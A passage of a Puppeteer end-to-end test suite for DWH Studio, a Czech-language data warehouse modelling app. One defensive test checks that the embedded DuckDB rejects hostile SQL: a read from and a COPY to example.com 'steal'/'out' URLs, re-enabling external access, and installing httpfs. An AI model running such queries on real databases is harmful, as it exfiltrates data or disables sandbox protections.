    await (code as unknown as { focus(): Promise<void> }).focus();
    await app.page.keyboard.type('_TXT', { delay: 20 });
    await sleep(900);
    expect((await app.texts('.rename-banner span'))[0]).toContain('STG_PROD.PROD_NM → PROD_NM_TXT');
    await app.click('Zobrazit a přepsat SQL');
    expect(await app.texts('.change-head code')).toEqual(['CORE_PROD_MERGE']);
    expect(await app.page.$$eval('.diff .add', (e) => e.map((x) => x.textContent))).toEqual(['+  S.PROD_NM_TXT,']);
    await app.click('Přepsat SQL');
    expect(await app.page.$('.rename-banner')).toBeNull();
  });

  it('keeps the ids of tables and columns through renames, and gives them to an older model', async () => {
    const idOf = (yaml: string, code: string) => new RegExp(`- id: (\\w+)\\n {4}name: [^\\n]*\\n {4}code: ${code}\\n`).exec(yaml)?.[1];
    await folder();
    const before = (await app.file('repo', 'tables/STG_PROD.yaml'))!;
    expect(idOf(before, 'PROD_NM')).toMatch(/^c\w+$/);
    await app.openTable('STG_PROD');
    const code = await app.page.evaluateHandle(() => [...document.querySelectorAll('table.columns-grid tbody tr:not(.fold-row)')].find((r) => (r.children[1].querySelector('input') as HTMLInputElement | null)?.value === 'Product Name')!.children[2].querySelector('input')!);
    await (code as unknown as { focus(): Promise<void> }).focus();
    await app.page.keyboard.type('_TXT', { delay: 20 });
    await app.setValue('.add-row input', 'Product Group');
    await app.click('+ Přidat sloupec');
    await sleep(900);
    await app.click('Uložit');
    await sleep(600);
    const after = (await app.file('repo', 'tables/STG_PROD.yaml'))!;
    expect(after.split('\n')[0]).toBe(before.split('\n')[0]);
    expect(idOf(after, 'PROD_NM_TXT')).toBe(idOf(before, 'PROD_NM'));
    expect(idOf(after, 'PROD_GRP')).toMatch(/^c\w{8}$/);
    expect(app.errors).toEqual([]);
    await app.page.close();

    // A model saved before format 9 has no ids: it opens, and saving writes them.
    const old = Object.fromEntries(
      Object.entries(example).map(([path, text]) => [
        path,
        path.startsWith('tables/') ? text.replace(/^id: .*\n/, '').replace(/- id: .*\n {4}name:/g, '- name:') : path === 'dwh-model.yaml' ? text.replace(/format_version: \d+/, 'format_version: 8') : text,
      ]),
    );
    expect(old['tables/CUST.yaml']).not.toContain('id:');
    app = await openApp(browser, { repo: old });
    await app.click('Otevřít složku');
    await sleep(500);
    expect((await app.page.$$('rect.d-box')).length).toBe(26);
    await app.click('Uložit');
    await sleep(800);
    expect(await app.file('repo', 'tables/CUST.yaml')).toBe(example['tables/CUST.yaml']);
    expect(await app.file('repo', 'dwh-model.yaml')).toContain('format_version: 10');
  });

  it('opens a model from a folder, saves it, and brings unsaved work back after a reload', async () => {
    await folder();
    expect((await app.texts('.model-name'))[0]).toContain('repo');
    await app.openTable('PROD');
    await app.setValue('.props textarea', 'Produkty banky – rozpracováno.', 1);
    await sleep(2200);
    await app.page.reload();
    await sleep(500);
    await app.click('Otevřít složku');
    await sleep(600);
    expect((await app.texts('.rename-banner span'))[0]).toContain('zůstala neuložená práce');
    await app.click('Obnovit');
    await app.openTable('PROD');
    expect(await app.page.$$eval('.props textarea', (e) => (e[1] as HTMLTextAreaElement).value)).toBe('Produkty banky – rozpracováno.');
    await app.click('Uložit');
    await sleep(600);
    expect(await app.file('repo', 'tables/PROD.yaml')).toContain('rozpracováno');
    expect((await app.texts('.topbar button.primary'))[0]).toBe('Uloženo');
    expect(await app.page.evaluate(() => Object.keys(localStorage).filter((k) => k.includes('draft')))).toEqual([]);
    expect(app.dialogs.filter(Boolean)).toEqual([]);
  });

  it('moves a table in the diagram without touching the others, and marks unsaved work in the tab title', async () => {
    await folder();
    const name = (await app.texts('.model-name'))[0].split(' · ')[0].trim();
    expect(await app.page.title()).toBe(`${name} – DWH Studio`);
    // Where each box is drawn, and its DOM node (a redrawn diagram must keep the nodes of the boxes that did not move).
    const boxes = () =>
      app.page.evaluate(() => {
        const w = window as unknown as { __nodes?: Map<string, Element> };
        const before = w.__nodes;
        w.__nodes = new Map();
        return [...document.querySelectorAll('g.viewport > g')].filter((g) => g.querySelector(':scope > rect.d-box')).map((g) => {
          const code = /\(([^)]+)\)/.exec(g.querySelector('title')!.textContent!)![1];
          w.__nodes!.set(code, g);
          const r = g.getBoundingClientRect();
          return { code, transform: g.getAttribute('transform'), same: before?.get(code) === g, x: r.x + 30, y: r.y + 10 };
        });
      });
    const start = await boxes();
    const prod = start.find((b) => b.code === 'PROD')!;
    await app.page.mouse.move(prod.x, prod.y);
    await app.page.mouse.down();
    await app.page.mouse.move(prod.x + 40, prod.y + 25, { steps: 5 });
    await app.page.mouse.up();
    await sleep(300);
    const moved = await boxes();
    expect(moved.every((b) => b.same)).toBe(true);
    expect(moved.filter((b, i) => b.transform !== start[i].transform).map((b) => b.code)).toEqual(['PROD']);
    expect(await app.page.title()).toBe(`● ${name} – DWH Studio`);
    await app.click('Změny');
    expect(await app.texts('.change-head code')).toEqual(['diagrams/all.yaml']);
    await app.page.keyboard.press('Escape');
    // Panning and zooming move the viewport only; a double click still opens the table.
    await app.page.mouse.move(5, 400);
    const canvas = (await (await app.page.$('.diagram-canvas'))!.boundingBox())!;
    await app.page.mouse.move(canvas.x + canvas.width - 20, canvas.y + 20);
    await app.page.mouse.wheel({ deltaY: -200 });
    await sleep(200);
    const zoomed = await boxes();
    expect(zoomed.map((b) => b.transform)).toEqual(moved.map((b) => b.transform));
    const acc = zoomed.find((b) => b.code === 'PROD')!;
    await app.page.mouse.click(acc.x, acc.y, { count: 2 });
    await sleep(300);
    expect(await app.texts('.editor-head code')).toEqual([expect.stringContaining('PROD')]);
    await app.click('Uložit');
    await sleep(600);
    expect(await app.page.title()).toBe(`${name} – DWH Studio`);
    expect(app.errors).toEqual([]);
  });

  it('shows the git branch of the folder and asks in its own dialogs', async () => {
    app = await openApp(browser, { repo: { ...example, '.git/HEAD': 'ref: refs/heads/feature/cards\n', '.git/config': '[remote "origin"]\n\turl = git@github.com:acme/dwh-model.git\n' } });
    await app.click('Otevřít složku');
    await sleep(500);
    expect(await app.texts('.topbar .branch')).toEqual(['⎇ feature/cards']);
    // The link that creates a pull request from the branch is offered once it is switched on in the settings.
    expect(await app.page.$('.topbar a.pull-request')).toBeNull();
    await app.click('Nastavení');
    await app.page.$eval('#set-pr', (c) => (c as HTMLElement).click());
    await sleep(200);
    expect(await app.page.$eval('.topbar a.pull-request', (a) => (a as HTMLAnchorElement).href)).toBe('https://github.com/acme/dwh-model/compare/feature/cards?expand=1');
    // Switching the branch in git shows when the window gets the focus back.
    await app.writeFile('repo', '.git/HEAD', 'ref: refs/heads/main\n');
    await app.page.evaluate(() => window.dispatchEvent(new Event('focus')));
    await sleep(500);
    expect(await app.texts('.topbar .branch')).toEqual(['⎇ main']);
    expect(await app.page.$('.rename-banner')).toBeNull();
    // Deleting asks in a dialog of the app (the test helper confirms it), not in the browser's.
    await app.openTable('CARD');
    await app.click('Smazat');
    await sleep(300);
    // The question lists what depends on the table and what a delete leaves broken.
    expect(app.dialogs).toHaveLength(1);
    expect(app.dialogs[0]).toMatch(/^Smazat tabulku CARD\?\n\nNa tabulce závisí:\n• /);
    expect(app.dialogs[0]).toContain('• Mapping CORE_CARD_MERGE tuto tabulku plní');
    expect(app.dialogs[0]).toContain('Vazby a mappingy se nesmažou');
    expect(await app.page.$('.ask-dialog')).toBeNull();
    expect(await app.texts('.table-item .code')).not.toContain('CARD');
    // A prompt takes the typed text.
    app.promptAnswer = 'Product Offer';
    await app.openTable('PROD');
    await app.click('Duplikovat');
    await sleep(400);
    expect(await app.texts('.editor-head code')).toEqual([expect.stringContaining('PROD_OFFER')]);
  });

  it('warns when files changed on disk and asks before overwriting them', async () => {
    await folder();
    await app.openTable('PROD');
    await app.setValue('.props textarea', 'Moje změna.', 1);
    // Meanwhile another program rewrites one file, removes another and adds a third.
    const cust = (await app.file('repo', 'tables/CUST.yaml'))!;
    await app.writeFile('repo', 'tables/CUST.yaml', `${cust}# edited in another editor\n`);
    await app.writeFile('repo', 'tables/TXN.yaml', undefined);
    await app.writeFile('repo', 'areas/risk.yaml', 'id: risk\nname: Rizika\n');
    await app.page.evaluate(() => window.dispatchEvent(new Event('focus')));
    await sleep(600);
    const banner = (await app.texts('.rename-banner span'))[0];
    expect(banner).toContain('Ve složce se změnily soubory modelu (3)');
    expect(banner).toContain('tables/CUST.yaml');

    // Saving asks first; the answer here is "yes, overwrite".
    await app.click('Uložit');
    await sleep(800);
    expect(app.dialogs.some((d) => d.includes('Ve složce se mezitím změnily soubory modelu') && d.includes('tables/TXN.yaml (smazaný)'))).toBe(true);
    expect(await app.file('repo', 'tables/CUST.yaml')).not.toContain('edited in another editor');
    expect(await app.file('repo', 'tables/TXN.yaml')).toBeDefined();
    expect(await app.file('repo', 'tables/PROD.yaml')).toContain('Moje změna.');
    // A file somebody added is not the model's to remove; the app keeps pointing at it until the model is reloaded.
    expect(await app.file('repo', 'areas/risk.yaml')).toBe('id: risk\nname: Rizika\n');
    await app.page.evaluate(() => window.dispatchEvent(new Event('focus')));
    await sleep(600);
    expect((await app.texts('.rename-banner span'))[0]).toContain('Ve složce se změnily soubory modelu (1): areas/risk.yaml');
    await app.click('Načíst ze složky');
    await sleep(600);
    expect(await app.page.$('.rename-banner')).toBeNull();
    await app.click('Oblasti');
    expect((await app.texts('.area-card strong')).includes('Rizika')).toBe(true);
  });

  it('runs the whole example in DuckDB from a local folder, with the network blocked', async () => {
    await demo();
    await app.useLocalEngine();
    expect((await app.texts('details.engine summary'))[0]).toContain('z lokální složky „duckdb-local“');
    const steps = await app.runTest();
    expect(app.errors).toEqual([]);
    expect(await app.texts('p.warn-text')).toHaveLength(1);
    expect(steps.filter((s) => s.startsWith('✗'))).toEqual([]);
    expect(steps).toHaveLength(30);
    expect(steps).toContain('✓ | Kvalita dat | 19 tabulek v pořádku |  |');
    expect(steps.at(-1)).toBe('✓ | Očekávaný výsledek | D_PROD | 4 |');
    expect(steps).toContain('✓ | Mapping | MART_F_TXN_INC | 10 |');

    // A wrong expectation is reported with the rows that differ.
    const openInTest = async (code: string) => {
      await app.page.evaluate((c) => ([...document.querySelectorAll('.test-list .table-item')].find((x) => x.querySelector('.code')?.textContent === c) as HTMLElement).click(), code);
      await sleep(600);
    };
    // A table picked on the left shows its rows in the database right at the top, without scrolling.
    await openInTest('D_PROD');
    expect(await app.texts('.sections button.active')).toEqual(['Data v databázi']);
    expect(await app.texts('.content p.muted.small')).toEqual(['4 řádků']);
    expect((await app.texts('.result-scroll th')).slice(0, 3)).toEqual(['PROD_KEY', 'PROD_CD', 'PROD_NM']);
    const top = await app.page.$eval('.result-scroll', (e) => e.getBoundingClientRect().top);
    expect(top).toBeLessThan(400);
    // The list tells what the batch did to each table: a mark and the number of rows.
    expect(await app.page.$$eval('.test-list .table-item', (items) => items.filter((i) => i.querySelector('.code')?.textContent === 'F_TXN').map((i) => [i.querySelector('.step-mark')!.textContent, i.querySelector('.row-count')!.textContent]))).toEqual([['✓', '10']]);
    await app.click('Kroky');
    // The mapping that loads it, its data quality and its expected result.
    expect((await app.texts('table.steps tbody tr')).length).toBe(3);
    await app.click('Očekávaný výsledek');
    await app.setValue('.data-grid tbody tr input', 'Jiný název', 1);
    const again = await app.runTest();
    expect(again.at(-1)).toMatch(/^✗ \| Očekávaný výsledek \| D_PROD \| 4 \| Sloupce PROD_CD, PROD_NM, CURR_FLG\. Chybí 1 očekávaných řádků: \(P-CUR, Jiný název, true\)/);

    // The console answers queries and reports database errors.
    expect(await app.page.$$eval('.test-list .table-item', (items) => items.filter((i) => i.querySelector('.code')?.textContent === 'D_PROD').map((i) => i.querySelector('.step-mark')!.textContent))).toEqual(['✗']);
    await app.click('SQL konzole');
    await app.select('.sql-actions-below select', 'F_TXN');
    await sleep(1200);
    expect(await app.texts('p.muted.small')).toContain('10 řádků');

    // The database is closed to the outside: a query (a hostile Source SQL as well) cannot read from the
    // network, bring an extension in, or switch that protection off again.
    const run = async (sql: string) => {
      await app.page.click('.sql-editor:not(.read-only) .cm-content');
      const mod = process.platform === 'darwin' ? 'Meta' : 'Control';
      await app.page.keyboard.down(mod);
      await app.page.keyboard.press('a');
      await app.page.keyboard.up(mod);
      await app.page.keyboard.type(sql);
      await app.click('Spustit SQL');
      await sleep(1500);
      return (await app.texts('pre.sql-error')).join(' | ');
    };
    const blocked = [
      await run("SELECT * FROM read_csv('https://example.com/steal.csv')"),
      await run("COPY (SELECT 1 AS X) TO 'https://example.com/out.csv'"),
      await run('SET enable_external_access = true'),
      await run('INSTALL httpfs'),
    ];
    if (process.env.SHOTS) await app.page.screenshot({ path: join(process.env.SHOTS, 'duckdb-closed.png') });
    expect(blocked[0]).toContain('disabled by configuration');
    expect(blocked[1]).toContain('disabled by configuration');
    expect(blocked[2]).toContain('the configuration has been locked');
    expect(app.network.filter((u) => u.includes('example.com') || u.includes('duckdb.org'))).toEqual([]);
  });

  it('refuses a DuckDB engine that is not the pinned one', async () => {
    await demo();
    await app.useLocalEngine(true);
    expect((await app.texts('p.warn-text')).join(' ')).toContain('neodpovídají očekávané verzi');
    expect((await app.texts('details.engine summary'))[0]).toContain('z internetu');
  });

  it('maps columns from sources and checks the SQL while it is written', async () => {
    await demo();
    await app.useLocalEngine();
    await app.click('Mappingy');
    await app.select('.new-mapping select', 'PROD');
    await app.click('+ Nový mapping');
    await app.setValue('.add-row input', 'STG_PROD');
    await app.setValue('.add-row input.alias', 'S');
    await app.click('+ Přidat zdroj');
    await app.click('Spárovat se zdroji');
    const lines = () => app.texts('.sql-editor:not(.read-only) .cm-line');
    expect((await lines()).filter(Boolean)).toEqual(['SELECT', 'S.PROD_CD,', 'S.PROD_NM,', 'S.SRC_SYS_CD', 'FROM STG.STG_PROD S']);
    expect((await app.texts('.lineage-hint')).slice(0, 2)).toEqual(['← STG_PROD.PROD_CD', '← STG_PROD.PROD_NM']);

    await app.page.evaluate(() => ([...document.querySelectorAll('label')].find((l) => l.textContent!.includes('kontrolovat SQL'))!.querySelector('input') as HTMLElement).click());
    const verdict = async () => {
      for (let i = 0; i < 80; i++) {
        const t = await app.texts('.sql-check .ok-text, .sql-check .err-text');
        if (t.length) return t[0];
        await sleep(400);
      }
      return '';
    };
    expect(await verdict()).toBe('✓ SQL i výrazy sloupců jsou v pořádku');
    await app.page.click('.sql-editor:not(.read-only) .cm-content');
    // To the end of the document, whatever the platform's shortcut for it is.
    for (const [modifier, key] of [['Control', 'End'], ['Meta', 'ArrowDown']] as const) {
      await app.page.keyboard.down(modifier);
      await app.page.keyboard.press(key);
      await app.page.keyboard.up(modifier);
    }
    await app.page.keyboard.type('WHERE S.NO_SUCH_COLUMN = 1');
    for (let i = 0; i < 40 && !(await app.texts('.sql-check .err-text')).length; i++) await sleep(400);
    expect((await app.texts('.sql-check .err-text'))[0]).toMatch(/^✗ Řádek 6: Binder Error: Table "S" does not have a column named "NO_SUCH_COLUMN"/);
  });

  it('produces the outputs: change script, documentation and SQL files in the folder', async () => {
    await folder();
    await app.openTable('PROD');
    await app.click('Sloupce (');
    await app.setValue('.add-row input', 'Product Category');
    await app.click('+ Přidat sloupec');
    await app.click('Výstupy');
    await app.click('Porovnání verzí');
    expect((await app.texts('.check-issues li')).join(' | ')).toContain('PROD nový sloupec PROD_CAT string(100)');
    expect((await app.texts('.sql-output .cm-line')).filter((l) => l.startsWith('ALTER'))).toEqual(['ALTER TABLE CORE.PROD ADD COLUMN PROD_CAT VARCHAR(100);']);
    // The same against another folder (e.g. a checkout of the main branch).
    await app.page.evaluate(() => ((window as unknown as { __nextFolder: string }).__nextFolder = 'main'));
    await app.click('Jiná složka');
    await sleep(600);
    expect(await app.page.$eval('.view-bar select', (e) => (e as HTMLSelectElement).selectedOptions[0].textContent)).toBe('složkou „main“');
    await app.page.evaluate(() => delete (window as unknown as { __nextFolder?: string }).__nextFolder);

    await app.click('Dokumentace');
    const doc = await app.page.$eval('iframe.doc-preview', (f) => (f as HTMLIFrameElement).srcdoc);
    expect(doc.split('<section class="table"').length - 1).toBe(26);
    // The diagram is always part of the document; a layer and the draft mark can be chosen.
    expect(doc.split('<svg ').length - 1).toBe(1);
    await app.select('.docs select', 'layer:CORE');
    await app.page.$$eval('.view-bar label.check input', (boxes) => (boxes[0] as HTMLInputElement).click());
    await sleep(250);
    const draft = await app.page.$eval('iframe.doc-preview', (f) => (f as HTMLIFrameElement).srcdoc);
    expect(draft.split('<section class="table"').length - 1).toBe(6);
    expect(draft).toContain('<body class="draft">');
    expect(draft).toContain('<p class="scope">Vrstva CORE – Core</p>');
    expect(draft.split('<svg ').length - 1).toBe(1);
    // The same document opens in a new window.
    const [popup] = await Promise.all([
      new Promise<import('puppeteer-core').Page>((resolve) => app.page.once('popup', (p) => resolve(p!))),
      app.click('Otevřít v novém okně'),
    ]);
    await popup.waitForSelector('section.table');
    expect(await popup.title()).toBe('Ukázkový model – banka – Vrstva CORE – Core – návrh modelu');
    expect(await popup.$$eval('section.table', (s) => s.length)).toBe(6);
    // A click on a table in the diagram, and on one in the contents, leads to its chapter.
    // The chapter is scrolled into the window (the last one cannot reach its very top).
    const nearTop = (page: { evaluate: typeof popup.evaluate }, id: string) => page.evaluate((i) => ((top) => top > -40 && top < window.innerHeight - 40)(document.getElementById(i)!.getBoundingClientRect().top), id);
    expect(await nearTop(popup, 't-TXN')).toBe(false);
    await (await popup.$('.diagram a[href="#t-TXN"]'))!.click();
    await sleep(1200);
    expect(await nearTop(popup, 't-TXN')).toBe(true);
    await (await popup.$('aside a[href="#t-ACC"]'))!.click();
    await sleep(1200);
    expect(await nearTop(popup, 't-ACC')).toBe(true);
    await popup.close();
    // The same in the preview inside the application.
    await app.page.bringToFront();
    const preview = (await (await app.page.$('iframe.doc-preview'))!.contentFrame())!;
    await (await preview.$('.diagram a[href="#t-TXN"]'))!.click();
    await sleep(1200);
    expect(await nearTop(preview, 't-TXN')).toBe(true);

    await app.click('Generované SQL');
    await app.click('Uložit SQL do složky modelu');
    await sleep(900);
    expect((await app.files('repo', 'generated/snowflake/ddl/')).length).toBe(27);
    expect((await app.files('repo', 'generated/snowflake/load/')).length).toBe(15);
    // The load plan with a job definition and the data quality checks go with the SQL.
    expect(await app.files('repo', 'generated/snowflake/orchestration/')).toHaveLength(2);
    expect(await app.file('repo', 'generated/snowflake/orchestration/airflow_dag.py')).toContain('("CORE_ACC_MERGE", "05_CORE_ACC_MERGE.sql", ["CORE_CUST_MERGE", "CORE_PROD_MERGE", "REF_CCY_MERGE", "CORE_BRNCH_MERGE"])');
    expect(await app.file('repo', 'generated/snowflake/tests/_summary.sql')).toContain("SELECT 'ACC_fk_CUST' AS CHECK_ID");
    expect((await app.texts('table.load-plan tbody tr')).length).toBe(15);
    expect((await app.texts('table.load-plan tbody tr'))[4]).toMatch(/^5\s*2\s*CORE_ACC_MERGE\s*CORE\.ACC\s*Merge \/ SCD1\s*CORE_CUST_MERGE, CORE_PROD_MERGE, REF_CCY_MERGE, CORE_BRNCH_MERGE/);
    expect(await app.file('repo', 'generated/snowflake/ddl/PROD.sql')).toContain('PROD_CAT');
    // Descriptions go to the database as comments; the table's own DDL section shows its foreign keys too.
    expect(await app.file('repo', 'generated/snowflake/ddl/PROD.sql')).toContain('COMMENT ON TABLE CORE.PROD IS');
    await app.click('Tabulky');
    await app.openTable('CUST');
    await app.click('DDL');
    const ddl = (await app.texts('.sql-output .cm-line')).join('\n');
    expect(ddl).toContain('COMMENT ON COLUMN CORE.CUST.CUST_KEY IS');
    expect(ddl).toContain('ALTER TABLE CORE.CUST ADD CONSTRAINT CUST_REF_CNTRY_FK');
  });

  it('remembers the dark theme and exports the diagram in light colours', async () => {
    await demo();
    await app.click('☾');
    expect(await app.page.evaluate(() => [document.documentElement.dataset.theme, localStorage.getItem('dwh-studio.theme')])).toEqual(['dark', 'dark']);
    await app.page.evaluate(() => {
      const original = URL.createObjectURL.bind(URL);
      URL.createObjectURL = (blob: Blob) => {
        void blob.text().then((t) => ((window as unknown as { __svg: string }).__svg = t));
        return original(blob);
      };
      ([...document.querySelectorAll('button')].find((b) => b.textContent!.includes('Export SVG')) as HTMLElement).click();
    });
    await sleep(400);
    const svg = await app.page.evaluate(() => (window as unknown as { __svg: string }).__svg);
    expect(svg).not.toContain('class=');
    expect(svg).not.toContain('var(');
    expect(svg.split('fill="rgb(255, 255, 255)"').length - 1).toBeGreaterThanOrEqual(26);
    expect(await app.page.evaluate(() => document.documentElement.dataset.theme)).toBe('dark');
  });

  it('takes cells from a spreadsheet, keeps tables at hand, runs commands from the search and remembers widths', async () => {
    await demo();
    await app.openTable('CUST');
    const paste = (selector: string, text: string) =>
      app.page.evaluate(
        (sel, value) => {
          const data = new DataTransfer();
          data.setData('text', value);
          document.querySelector(sel)!.dispatchEvent(new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }));
        },
        selector,
        text,
      );
    const names = () => app.page.$$eval('.columns-grid tr[data-index] td:nth-child(2) input', (a) => a.map((x) => (x as HTMLInputElement).value));
    const before = await names();

    // A block pasted into the field for a new column adds columns; one pasted into a cell writes from that cell on.
    await paste('.editor .add-row input', 'Opening Date\t\tdate\t\t\tNOT NULL\tDate the account was opened\tDatum otevření\nCredit Limit\tCRD_LMT\tdecimal(18,2)\n');
    await sleep(300);
    expect(await names()).toEqual([...before, 'Opening Date', 'Credit Limit']);
    expect(await app.texts('.paste-note')).toEqual(['Vloženo ze schránky: 0 upraveno, 2 přidáno.']);
    const cell = (n: number, field: string) => `.columns-grid tr[data-index]:nth-last-of-type(${n}) td:nth-child(${field})`;
    const userRows = await app.page.$$eval('.columns-grid tr[data-index]', (a) => a.map((r) => r.querySelector('td:nth-child(2) input') !== null));
    // Rows of the two new columns, counted from the end of the grid (audit columns follow them).
    const fromEnd = userRows.length - userRows.lastIndexOf(true);
    expect(await app.page.$eval(`${cell(fromEnd + 1, '4')} input`, (x) => (x as HTMLInputElement).value)).toBe('date');
    expect(await app.page.$eval(`${cell(fromEnd + 1, '7')} input`, (x) => (x as HTMLInputElement).checked)).toBe(false);
    expect(await app.page.$eval(`${cell(fromEnd + 1, '9')} textarea`, (x) => (x as HTMLTextAreaElement).value)).toBe('Datum otevření');
    await paste(`${cell(fromEnd + 1, '8')} textarea`, 'Opened on\tOtevřeno dne\nLimit\tLimit úvěru');
    await sleep(300);
    expect(await app.page.$eval(`${cell(fromEnd + 1, '9')} textarea`, (x) => (x as HTMLTextAreaElement).value)).toBe('Otevřeno dne');
    expect(await app.page.$eval(`${cell(fromEnd, '9')} textarea`, (x) => (x as HTMLTextAreaElement).value)).toBe('Limit úvěru');
    await app.ctrl('z');
    await app.ctrl('z');
    expect(await names()).toEqual(before);

    // A favourite table and the tables opened last stand above the layers; a filter hides the two groups.
    await app.page.click('.editor-head button.favourite');
    expect(await app.texts('.quick-group .layer')).toEqual(['▾Oblíbené1', '▾Naposledy otevřené1']);
    await app.click('Diagram');
    await app.click('Tabulky');
    // A click as the user makes it: the item of the list takes the focus.
    await app.page.evaluate(() => {
      const item = [...document.querySelectorAll<HTMLElement>('.table-list > div:not(.quick-group) .table-item')].find((x) => x.querySelector('.code')!.textContent === 'ACC')!;
      item.focus();
      item.click();
    });
    await sleep(300);
    // The list does not move while it is walked: ACC joins the recent ones when the view is opened again.
    expect(await app.texts('.quick-group .code')).toEqual(['CUST', 'CUST']);
    expect(await app.texts('.table-item.active .code')).toEqual(['ACC']);
    await app.click('Diagram');
    await app.click('Tabulky');
    expect(await app.texts('.quick-group .layer')).toEqual(['▾Oblíbené1', '▾Naposledy otevřené2']);
    expect(await app.texts('.quick-group .code')).toEqual(['CUST', 'ACC', 'CUST']);
    if (process.env.SHOTS) await app.page.screenshot({ path: join(process.env.SHOTS, 'quick.png') });
    await app.setValue('.view-bar input', 'acc');
    expect(await app.texts('.quick-group .layer')).toEqual([]);
    await app.setValue('.view-bar input', '');

    // The width of the list and of a column of the grid follow the drag and stay after another table is opened.
    const width = (selector: string) => app.page.$eval(selector, (x) => (x as HTMLElement).offsetWidth);
    const dragBy = async (selector: string, dx: number) => {
      const box = (await (await app.page.$(selector))!.boundingBox())!;
      await app.page.mouse.move(box.x + box.width / 2, box.y + 10);
      await app.page.mouse.down();
      await app.page.mouse.move(box.x + box.width / 2 + dx, box.y + 10, { steps: 4 });
      await app.page.mouse.up();
      await sleep(200);
    };
    expect(await width('.sidebar')).toBe(300);
    await dragBy('.side-resizer', 120);
    expect(await width('.sidebar')).toBe(420);
    const code = await width('.columns-grid th:nth-child(3)');
    await dragBy('.columns-grid th:nth-child(3) .col-resizer', 80);
    expect(await width('.columns-grid th:nth-child(3)')).toBe(code + 80);
    await app.openTable('CUST');
    expect(await width('.sidebar')).toBe(420);
    expect(await width('.columns-grid th:nth-child(3)')).toBe(code + 80);

    // The search runs commands as well: "nova tab" opens the form of a new table, from any tab.
    await app.click('Diagram');
    await app.ctrl('k');
    await app.page.type('.search-input', 'nova tab');
    expect((await app.texts('.search-hit.active'))[0]).toContain('Nová tabulka');
    await app.page.keyboard.press('Enter');
    await sleep(400);
    expect(await app.texts('.tabs button.active')).toEqual(['Tabulky']);
    expect((await app.page.$$('form.new-table')).length).toBe(1);

    // With the list put away, the empty page offers the way back to it.
    await app.ctrl('k');
    await app.page.type('.search-input', 'skryt seznam');
    await app.page.keyboard.press('Enter');
    await sleep(300);
    expect(await width('.sidebar')).toBe(0);
    await app.click('Mappingy');
    await app.click('Zobrazit seznam vlevo');
    expect(await width('.sidebar')).toBe(420);
  });
});
